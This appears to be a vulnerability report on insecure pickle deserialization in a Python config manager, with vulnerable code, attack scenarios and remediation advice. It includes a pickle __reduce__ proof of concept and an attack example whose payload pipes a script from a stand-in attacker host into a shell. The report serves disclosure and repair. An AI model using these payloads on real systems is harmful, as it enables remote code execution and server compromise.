# Known Issue: Insecure Pickle Deserialization

## Issue Summary

**Severity**: 🔴 **CRITICAL**  
**Type**: Remote Code Execution (RCE) via Insecure Deserialization  
**CWE**: [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)  
**CVSS Score**: 9.8 (Critical)

## Problem Description

The application uses Python's `pickle` module to serialize and deserialize user configuration data. The `pickle` module is inherently unsafe when handling untrusted data because it can execute arbitrary code during deserialization.

### Affected Components

**File**: `src/config_manager.py`

**Vulnerable Functions**:

1. **`load_config_from_data(config_data: bytes)`** (Line 68-79)
   ```python
   def load_config_from_data(self, config_data: bytes) -> Dict[str, Any]:
       # VULNERABLE: No validation before deserialization
       config = pickle.loads(config_data)
       return config
   ```

2. **`import_config_file(file_path: str)`** (Line 81-94)
   ```python
   def import_config_file(self, file_path: str) -> Dict[str, Any]:
       with open(file_path, 'rb') as f:
           # VULNERABLE: Loading user-uploaded file with pickle
           config = pickle.load(f)
       return config
   ```

3. **`load_config(user_id: str)`** (Line 45-65)
   ```python
   def load_config(self, user_id: str) -> Dict[str, Any]:
       # ...
       with open(config_path, 'rb') as f:
           # VULNERABLE: Deserializing untrusted data with pickle
           config = pickle.load(f)
       return config
   ```

## Technical Details

### How Pickle Deserialization Works

When Python unpickles an object, it reconstructs the object by:
1. Reading the serialized byte stream
2. Calling special methods like `__reduce__()`, `__setstate__()`, etc.
3. Executing the instructions encoded in the pickle data

**An attacker can abuse this by**:
- Defining a class with a malicious `__reduce__()` method
- Serializing an instance of that class
- Sending the serialized data to the vulnerable application
- The application executes the attacker's code during deserialization

### Proof of Concept

```python
import pickle
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code executes during unpickling
        return (os.system, ('whoami > pwned.txt',))

# Attacker creates payload
payload = pickle.dumps(MaliciousPayload())

# Victim application unpickles it
config = pickle.loads(payload)  # Code executes here!
```

## Attack Scenarios

### Scenario 1: API Endpoint Exploitation

**Endpoint**: `POST /config/import`

**Attack Steps**:
1. Attacker crafts malicious pickle payload
2. Base64-encodes the payload
3. Sends POST request with malicious data
4. Server deserializes and executes attacker's code

**Example**:
```python
import pickle
import base64
import requests

class RCE:
    def __reduce__(self):
        import os
        return (os.system, ('curl http://attacker.com/shell.sh | sh',))

payload = base64.b64encode(pickle.dumps(RCE())).decode()
requests.post('http://target.com/config/import', 
              json={'config_data': payload})
```

### Scenario 2: Configuration File Upload

**Attack Steps**:
1. Attacker creates malicious `.config` file
2. Uploads file through web interface
3. Server loads file with `pickle.load()`
4. Malicious code executes

### Scenario 3: Stored Configuration Poisoning

**Attack Steps**:
1. Attacker gains write access to config directory (via other vulnerability)
2. Replaces legitimate config files with malicious pickles
3. Next time user loads config, payload executes

## Impact Assessment

### Immediate Impact

1. **Remote Code Execution**
   - Attacker can run arbitrary commands on the server
   - Full system compromise possible

2. **Data Exfiltration**
   - Read sensitive files (`/etc/passwd`, `.env`, database credentials)
   - Access environment variables and secrets
   - Steal source code and intellectual property

3. **Persistent Access**
   - Install backdoors
   - Create new user accounts
   - Establish reverse shells

4. **Lateral Movement**
   - Use compromised server to attack internal network
   - Pivot to other systems
   - Access cloud resources via stolen credentials

### Business Impact

- **Confidentiality Breach**: Customer data exposed
- **Integrity Loss**: Malicious code injection, data tampering
- **Availability Impact**: Service disruption via DoS or ransomware
- **Compliance Violations**: GDPR, PCI-DSS, SOC 2, etc.
- **Reputation Damage**: Loss of customer trust
- **Financial Loss**: Incident response costs, legal fees, fines

## Test Results

### Security Test Failures

Running `pytest tests/test_security.py` produces these failures (which confirm the vulnerability):

```
FAILED test_security.py::TestPickleDeserializationVulnerability::test_pickle_deserialization_allows_code_execution
FAILED test_security.py::TestPickleDeserializationVulnerability::test_config_file_upload_enables_rce
FAILED test_security.py::TestPickleDeserializationVulnerability::test_api_endpoint_vulnerable_to_payload_injection
FAILED test_security.py::TestVulnerabilityImpact::test_attacker_can_read_environment_variables
```

Each failure indicates that:
- The file `pwned.txt` was created (proof of code execution)
- The application did not prevent deserialization
- No validation was performed on input data

## Root Cause Analysis

### Why This Happened

1. **Unsafe Library Choice**
   - `pickle` was chosen for serialization without security consideration
   - Developers may not have been aware of pickle's dangers

2. **Lack of Input Validation**
   - No validation before deserialization
   - User input treated as trusted data

3. **Missing Security Review**
   - Code not reviewed for security vulnerabilities
   - No threat modeling performed

4. **Performance Over Security**
   - Pickle chosen for "performance optimization"
   - Security trade-offs not properly evaluated

## Remediation Strategies

### Short-Term Fixes (Immediate)

#### 1. **Replace pickle with JSON**

**Before (Vulnerable)**:
```python
import pickle

def load_config_from_data(self, config_data: bytes) -> Dict[str, Any]:
    config = pickle.loads(config_data)
    return config
```

**After (Secure)**:
```python
import json

def load_config_from_data(self, config_data: bytes) -> Dict[str, Any]:
    try:
        config = json.loads(config_data.decode('utf-8'))
        # Validate config structure
        if not isinstance(config, dict):
            raise ValueError("Config must be a dictionary")
        return config
    except (json.JSONDecodeError, UnicodeDecodeError) as e:
        raise ValueError(f"Invalid config data: {e}")
```

#### 2. **Add Input Validation**

```python
def validate_config(config: Dict[str, Any]) -> bool:
    """Validate config structure and values."""
    allowed_keys = {'theme', 'line_numbers', 'font_size', 'tab_width', 'show_whitespace'}
    allowed_themes = {'monokai', 'github', 'vim', 'solarized'}
    
    # Check keys
    if not set(config.keys()).issubset(allowed_keys):
        return False
    
    # Check theme value
    if 'theme' in config and config['theme'] not in allowed_themes:
        return False
    
    # Check numeric values
    if 'font_size' in config and not (8 <= config['font_size'] <= 72):
        return False
    
    return True
```

#### 3. **Implement HMAC Signatures** (if pickle must be used)

```python
import hmac
import hashlib
import pickle

SECRET_KEY = os.environ.get('CONFIG_SECRET_KEY', 'change-me')

def save_config_signed(config: Dict[str, Any]) -> bytes:
    """Serialize and sign config."""
    pickled = pickle.dumps(config)
    signature = hmac.new(SECRET_KEY.encode(), pickled, hashlib.sha256).digest()
    return signature + pickled

def load_config_signed(data: bytes) -> Dict[str, Any]:
    """Verify signature and deserialize."""
    signature, pickled = data[:32], data[32:]
    expected_sig = hmac.new(SECRET_KEY.encode(), pickled, hashlib.sha256).digest()
    
    if not hmac.compare_digest(signature, expected_sig):
        raise ValueError("Invalid signature - config tampered!")
    
    return pickle.loads(pickled)
```

### Medium-Term Fixes

#### 4. **Use Safe Serialization Formats**

- **JSON**: Human-readable, widely supported, no code execution
- **YAML (safe_load)**: More features than JSON, safe when used correctly
- **TOML**: Good for config files, type-safe
- **MessagePack**: Binary format, efficient, no code execution

#### 5. **Implement Sandboxing**

```python
import subprocess
import json

def deserialize_in_sandbox(config_data: bytes) -> Dict[str, Any]:
    """Deserialize in isolated subprocess."""
    # Run deserialization in restricted subprocess
    result = subprocess.run(
        ['python', '-c', f'import json; print(json.loads({config_data!r}))'],
        capture_output=True,
        timeout=1,
        check=True
    )
    return json.loads(result.stdout)
```

#### 6. **Add Rate Limiting & Monitoring**

```python
from functools import wraps
import time

def rate_limit(max_calls: int, period: int):
    """Rate limit decorator."""
    calls = []
    
    def decorator(func):
        @wraps(func)
        def wrapper(*args, **kwargs):
            now = time.time()
            calls[:] = [c for c in calls if c > now - period]
            
            if len(calls) >= max_calls:
                raise Exception("Rate limit exceeded")
            
            calls.append(now)
            return func(*args, **kwargs)
        return wrapper
    return decorator

@rate_limit(max_calls=10, period=60)
def load_config_from_data(self, config_data: bytes):
    # ... implementation
```

### Long-Term Fixes

#### 7. **Security Architecture Review**

- Conduct threat modeling for entire application
- Implement defense in depth
- Regular security audits and penetration testing

#### 8. **Principle of Least Privilege**

- Run application with minimal OS permissions
- Use containerization (Docker) with restricted capabilities
- Implement SELinux/AppArmor policies

#### 9. **Web Application Firewall (WAF)**

- Deploy WAF to detect malicious payloads
- Block suspicious pickle data patterns
- Monitor for exploitation attempts

#### 10. **Security Training**

- Train developers on secure coding practices
- OWASP Top 10 awareness
- Regular security workshops

## Verification

### Testing the Fix

After implementing remediation:

```bash
# All security tests should PASS after fix
python -m pytest tests/test_security.py -v

# No pwned.txt file should be created
ls pwned.txt  # Should not exist
```

### Security Checklist

- [ ] Removed all `pickle.load()` and `pickle.loads()` calls
- [ ] Replaced with safe serialization (JSON, YAML safe_load)
- [ ] Added input validation for all user data
- [ ] Implemented authentication/authorization
- [ ] Added rate limiting
- [ ] Enabled security logging and monitoring
- [ ] Conducted security code review
- [ ] Updated security documentation

## Additional Resources

### Documentation

- [Python pickle security warning](https://docs.python.org/3/library/pickle.html#module-pickle)
- [OWASP Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [CWE-502](https://cwe.mitre.org/data/definitions/502.html)

### Similar Vulnerabilities

- **CVE-2013-0156**: Ruby on Rails YAML deserialization
- **CVE-2015-5254**: Apache ActiveMQ Java deserialization
- **CVE-2017-5638**: Apache Struts2 OGNL injection

### Security Tools

- **Bandit**: Python security linter (detects pickle usage)
- **Safety**: Check dependencies for known vulnerabilities
- **Snyk**: Continuous security monitoring

## Timeline

- **Discovery Date**: 2026-02-02
- **Severity Assessment**: 2026-02-02 (Critical)
- **Remediation Plan**: Immediate action required
- **Expected Fix Date**: Within 24 hours
- **Verification Date**: After fix implementation

## Contact

For security concerns, contact the security team immediately.

**DO NOT disclose this vulnerability publicly until it is fixed.**
